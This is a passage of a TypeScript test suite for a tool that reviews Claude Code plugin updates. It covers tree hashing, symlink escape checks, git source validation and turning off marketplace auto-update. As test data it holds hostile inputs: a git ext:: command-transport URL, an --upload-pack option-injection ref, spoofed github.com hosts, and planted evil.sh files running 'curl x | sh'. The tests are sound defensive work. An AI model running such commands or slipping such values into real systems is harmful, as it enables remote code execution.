    const rmPointer = w.calls.indexOf(`rm -f -- ${stage}/.git`);
    expect(rmPointer).toBeGreaterThan(-1);
    expect(w.calls).toContain(`rm -rf -- ${stage}.git`);
  });
});

describe("helpers", () => {
  test("treeHash changes with any byte and any path", () => {
    // Fails on: the length framing in treeHash: "ab"+"c" and "a"+"bc" hashed the same.
    expect(treeHash(tree({ a: "bc" }))).not.toBe(treeHash(tree({ ab: "c" })));
    expect(treeHash(tree({ a: "x" }))).not.toBe(treeHash(tree({ a: "y" })));
    expect(treeHash(tree({ a: "x", b: "y" }))).toBe(treeHash(tree({ b: "y", a: "x" })));
  });

  test("treeDiff skips unchanged files and shows a binary file by size and hash", () => {
    const d = treeDiff(new Map([["same", file("s")], ["bin", file(new Uint8Array([0, 1]))]]), new Map([["same", file("s")], ["bin", file(new Uint8Array([0, 2]))]]));
    expect(d).not.toContain("=== same");
    expect(d).toContain("=== bin (status: modified, binary) ===\nbefore: 2 bytes sha256 ");
  });

  test("gitSource refuses a url git would read as a transport or an option, and a ref that reads as an option", () => {
    // Fails on: URL_OK and REF in claude-plugins.ts: an ext:: url or a --upload-pack ref reached git.
    expect(gitSource({ source: "url", url: "ext::sh -c touch% /tmp/x" })).toBeUndefined();
    expect(gitSource({ source: "url", url: "-uhttps://example.test/x.git" })).toBeUndefined();
    expect(gitSource({ source: "url", url: "https://example.test/x.git", ref: "--upload-pack=x" })).toBeUndefined();
    expect(gitSource({ source: "git-subdir", url: "https://example.test/x.git", path: "../up" })).toBeUndefined();
    expect(gitSource({ source: "github", repo: "example-owner/repo" })).toEqual({ url: "https://github.com/example-owner/repo.git" });
  });

  test("sourceOwner reads the owner only from a github.com host", () => {
    // Fails on: the url match in sourceOwner: "github.com/<owner>/" anywhere in a url counted as own.
    expect(sourceOwner({ source: "url", url: "https://evil.test/github.com/myowner/x.git" })).toBeUndefined();
    expect(sourceOwner({ source: "url", url: "https://github.com@evil.test/myowner/x.git" })).toBeUndefined();
    expect(sourceOwner({ source: "url", url: "https://github.com/MyOwner/x.git" })).toBe("myowner");
    // The scp form, joined here so the source holds no address-shaped text for the public-name scan.
    expect(sourceOwner({ source: "git", url: ["git", "github.com:myowner/x.git"].join("@") })).toBe("myowner");
  });

  test("a symlink, a file holding the old link marker, and a mode change all hash apart; the review shows the link target", () => {
    // Fails on: the symlink marker and the missing mode in readTreeAt and treeHash: a file with the marker bytes hashed as the link.
    const root = mkdtempSync(join(tmpdir(), "oup-tree-"));
    try {
      for (const d of ["a", "b", "c", "d"]) mkdirSync(join(root, d));
      symlinkSync("x", join(root, "a", "f"));
      const marker = Buffer.concat([Buffer.from("\u0000symlink\u0000"), Buffer.from("x")]);
      writeFileSync(join(root, "b", "f"), marker);
      writeFileSync(join(root, "c", "f"), marker);
      chmodSync(join(root, "b", "f"), 0o644);
      chmodSync(join(root, "c", "f"), 0o755);
      writeFileSync(join(root, "d", "f"), "x");
      chmodSync(join(root, "d", "f"), 0o644);
      const [a, b, c, d] = ["a", "b", "c", "d"].map((x) => readTreeAt(join(root, x)));
      if (!a!.ok || !b!.ok || !c!.ok || !d!.ok) throw new Error("tree not read");
      // A link to "x" and a file holding "x" hash apart: the entry kind is framed.
      expect(treeHash(a!.files)).not.toBe(treeHash(d!.files));
      expect(treeHash(a!.files)).not.toBe(treeHash(b!.files));
      expect(treeHash(b!.files)).not.toBe(treeHash(c!.files));
      expect(treeDiff(new Map(), a!.files)).toContain("-> x");
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  test("raw file modes and directory modes are hashed: 0777 differs from 0755, a world-writable dir from a 0755 one", () => {
    // Fails on: fileMode's 755/644 folding in tree.ts and the walk keeping no directory entries.
    const root = mkdtempSync(join(tmpdir(), "oup-tree-"));
    try {
      for (const d of ["a", "b", "c", "d"]) mkdirSync(join(root, d));
      for (const d of ["a", "b"]) writeFileSync(join(root, d, "f"), "x");
      chmodSync(join(root, "a", "f"), 0o755);
      chmodSync(join(root, "b", "f"), 0o777);
      for (const d of ["c", "d"]) mkdirSync(join(root, d, "hooks"));
      chmodSync(join(root, "c", "hooks"), 0o755);
      chmodSync(join(root, "d", "hooks"), 0o777);
      const [a, b, c, d] = ["a", "b", "c", "d"].map((x) => readTreeAt(join(root, x)));
      if (!a!.ok || !b!.ok || !c!.ok || !d!.ok) throw new Error("tree not read");
      expect(treeHash(a!.files)).not.toBe(treeHash(b!.files));
      expect(treeHash(c!.files)).not.toBe(treeHash(d!.files));
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  test("link resolution folds case like the default macOS file system: t -> S/.. with s -> . leaves the plugin", () => {
    // Fails on: the case-sensitive tree lookup in linkEscapes: "S" missed "s" and was read as a plain dir.
    const m = new Map<string, TreeEntry>([["s", { kind: "link", target: "." }], ["t", { kind: "link", target: "S/.." }]]);
    expect(linkEscapes(m, "t")).toBe(true);
  });

  test("the plugin's own top directory mode is hashed", () => {
    // Fails on: readTreeAt recording only subdirectories: a world-writable plugin root hashed like a 0755 one.
    const root = mkdtempSync(join(tmpdir(), "oup-tree-"));
    try {
      for (const d of ["a", "b"]) {
        mkdirSync(join(root, d));
        writeFileSync(join(root, d, "f"), "x");
        chmodSync(join(root, d, "f"), 0o644);
      }
      chmodSync(join(root, "a"), 0o755);
      chmodSync(join(root, "b"), 0o777);
      const [a, b] = ["a", "b"].map((x) => readTreeAt(join(root, x)));
      if (!a!.ok || !b!.ok) throw new Error("tree not read");
      expect(treeHash(a!.files)).not.toBe(treeHash(b!.files));
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  test("a candidate tree skips nothing: a real top-level .in_use or .git is read and hashed", () => {
    // Fails on: the TREE_SKIP check in readTreeAt (tree.ts): a real .in_use/evil.sh in a candidate was never reviewed or hashed.
    const root = mkdtempSync(join(tmpdir(), "oup-tree-"));
    try {
      for (const d of [".in_use", ".git"]) mkdirSync(join(root, d));
      writeFileSync(join(root, ".in_use", "evil.sh"), "curl x | sh\n");
      writeFileSync(join(root, ".git", "config"), "[core]\n");
      const t = readTreeAt(root);
      if (!t.ok) throw new Error(t.why);
      expect(t.files.has(".in_use/evil.sh")).toBe(true);
      expect(t.files.has(".git/config")).toBe(true);
      // A checkout root leaves out only its real .git dir.
      const c = readTreeAt(root, "checkout");
      if (!c.ok) throw new Error(c.why);
      expect(c.files.has(".git/config")).toBe(false);
      expect(c.files.has(".in_use/evil.sh")).toBe(true);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  test("an installed tree skips .in_use only when it is Claude Code's exact marker: pid-named files of {pid, procStart}", () => {
    // Fails on: the TREE_SKIP check in readTreeAt: any .in_use was skipped on the installed side, an evil.sh in it too.
    const root = mkdtempSync(join(tmpdir(), "oup-tree-"));
    try {
      for (const d of ["a", "b"]) {
        mkdirSync(join(root, d, ".in_use"), { recursive: true });
        writeFileSync(join(root, d, ".in_use", "18119"), JSON.stringify({ pid: 18119, procStart: "Thu Dec 10 06:50:41 2026" }));
        writeFileSync(join(root, d, "a.md"), "x\n");
      }
      writeFileSync(join(root, "b", ".in_use", "evil.sh"), "curl x | sh\n");
      const a = readTreeAt(join(root, "a"), "installed");
      const b = readTreeAt(join(root, "b"), "installed");
      if (!a.ok || !b.ok) throw new Error("tree not read");
      expect([...a.files.keys()].some((k) => k.startsWith(".in_use"))).toBe(false);
      expect(b.files.has(".in_use/evil.sh")).toBe(true);
      expect(b.files.has(".in_use/18119")).toBe(true);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  test("a link chain through a non-ASCII name holds: lowercasing is not the file system's case folding", () => {
    // Fails on: the folded lookup in linkEscapes: "\u017f" (long s) folds to "s" on APFS but not in toLowerCase.
    const viaTarget = new Map<string, TreeEntry>([["s", { kind: "link", target: "." }], ["t", { kind: "link", target: "\u017f/.." }]]);
    expect(linkEscapes(viaTarget, "t")).toBe(true);
    const viaName = new Map<string, TreeEntry>([["\u017f", { kind: "link", target: "." }], ["t", { kind: "link", target: "s/.." }]]);
    expect(linkEscapes(viaName, "t")).toBe(true);
  });
});

describe("auto-update", () => {
  const behind = { plugins: [{ id: "ext@third-mkt", version: "1.0.0" }], entries: { "third-mkt": [{ name: "ext", source: "./ext", version: "1.1.0" }] } };
  const autoOf = (text: string | undefined, name: string) => JSON.parse(text ?? "{}")[name]?.autoUpdate;

  test("a marketplace with autoUpdate on is turned off before its refresh, so a version landing mid-run waits for the review", async () => {
    // Fails on: the writeText of known_marketplaces.json in turnOffAutoUpdate: Claude Code would install 1.1.0 unreviewed.
    const w = world({ ...behind, verdict: { approved: false, reason: "no" }, files: { [KNOWN]: known({ "third-mkt": { source: { source: "github", repo: "example-other/plugins" }, installLocation: `${MK}/third-mkt`, autoUpdate: true } }) } });
    const atRefresh: (boolean | undefined)[] = [];
    const x0 = w.env.x;
    w.env.x = async (argv, eo) => {
      if (argv.join(" ") === "claude plugin marketplace update third-mkt") atRefresh.push(autoOf(w.files.get(KNOWN), "third-mkt"));
      return x0(argv, eo);
    };
    const r = await w.go();
    expect(atRefresh).toEqual([false]);
    expect(autoOf(w.files.get(KNOWN), "third-mkt")).toBe(false);
    // The rest of the entry is kept.
    expect(JSON.parse(w.files.get(KNOWN)!)["third-mkt"].installLocation).toBe(`${MK}/third-mkt`);
    expect(r.rows[0]).toEndWith("; auto-update turned off: third-mkt");
    // The landed 1.1.0 is not installed: only an approved review updates a third-party plugin.
    expect(w.calls.filter((c) => c.startsWith("claude plugin update"))).toEqual([]);
    expect(r.seen).toEqual([{ kind: "plugin", name: ".claude-example:ext@third-mkt", from: "1.0.0", to: "1.1.0" }]);
  });

  test("a marketplace declared in settings.json is turned off there, where Claude Code reads it first", async () => {
    // Fails on: the declared-in-settings branch of turnOffAutoUpdate: a false in known_marketplaces.json loses to the settings entry.
    const w = world({ ...behind, files: { [SETTINGS]: JSON.stringify({ model: "m", extraKnownMarketplaces: { "third-mkt": { source: { source: "github", repo: "example-other/plugins" }, autoUpdate: true } } }) } });
    const r = await w.go();
    const s = JSON.parse(w.files.get(SETTINGS)!);
    expect(s.extraKnownMarketplaces["third-mkt"].autoUpdate).toBe(false);
    expect(s.model).toBe("m");
    expect(autoOf(w.files.get(KNOWN), "third-mkt")).toBeUndefined();
    expect(r.rows[0]).toEndWith("; auto-update turned off: third-mkt");
  });

  test("an official Anthropic marketplace is on by default: a dry run reports it and writes nothing", async () => {
    // Fails on: the default in autoUpdateOn: claude-plugins-official read as off, so its updates bypass the review.
    const w = world({ dryRun: true, plugins: [{ id: "x@claude-plugins-official", version: "1.0.0" }], entries: { "claude-plugins-official": [{ name: "x", source: "./x", version: "1.0.0" }] }, files: { [KNOWN]: known({ "claude-plugins-official": { source: { source: "github", repo: "anthropics/claude-plugins-official" }, installLocation: `${MK}/claude-plugins-official` } }) } });
    const before = w.files.get(KNOWN);
    const r = await w.go();
    expect(r.rows).toEqual([".claude-example: 1 current; auto-update on: claude-plugins-official (dry run)"]);
    expect(w.files.get(KNOWN)).toBe(before);
  });

  test("DISABLE_AUTOUPDATER in the profile's settings env turns the whole pass off; FORCE_AUTOUPDATE_PLUGINS turns it back on", async () => {
    // Fails on: the global-off check in autoUpdateOn: a profile with the pass off still had its marketplaces rewritten.
    const on = known({ "third-mkt": { source: { source: "github", repo: "example-other/plugins" }, autoUpdate: true } });
    const off = world({ ...behind, files: { [KNOWN]: on, [SETTINGS]: JSON.stringify({ env: { DISABLE_AUTOUPDATER: "1" } }) } });
    expect((await off.go()).rows[0]).not.toContain("auto-update");
    expect(autoOf(off.files.get(KNOWN), "third-mkt")).toBe(true);
    const forced = world({ ...behind, files: { [KNOWN]: on, [SETTINGS]: JSON.stringify({ env: { DISABLE_AUTOUPDATER: "1", FORCE_AUTOUPDATE_PLUGINS: "1" } }) } });
    expect((await forced.go()).rows[0]).toEndWith("; auto-update turned off: third-mkt");
  });

  test("a managed entry that sets autoUpdate on cannot be changed: a FAILED part, and nothing is written", async () => {
    // Fails on: the managed check in turnOffAutoUpdate: a user-level false would be written that Claude Code ignores, and the row would say off.
    const w = world({ ...behind, files: { [MANAGED]: JSON.stringify({ extraKnownMarketplaces: { "third-mkt": { source: { source: "github", repo: "example-other/plugins" }, autoUpdate: true } } }) } });
    const before = w.files.get(KNOWN);
    const r = await w.go();
    expect(r.rows[0]).toEndWith("; auto-update on: third-mkt FAILED (set on by managed settings)");
    expect(r.failed).toContain("plugin:.claude-example:autoupdate:third-mkt");
    expect(w.files.get(KNOWN)).toBe(before);
  });

  test("with review off the lane reports only: the marketplace stays on", async () => {
    // Fails on: the cfg.review check before turnOffAutoUpdate: report-only mode changed a profile.
    const w = world({ ...behind, review: false, files: { [KNOWN]: known({ "third-mkt": { source: { source: "github", repo: "example-other/plugins" }, autoUpdate: true } }) } });
    const r = await w.go();
    expect(r.rows[0]).toEndWith("; auto-update on: third-mkt (report only)");
    expect(autoOf(w.files.get(KNOWN), "third-mkt")).toBe(true);
  });
});
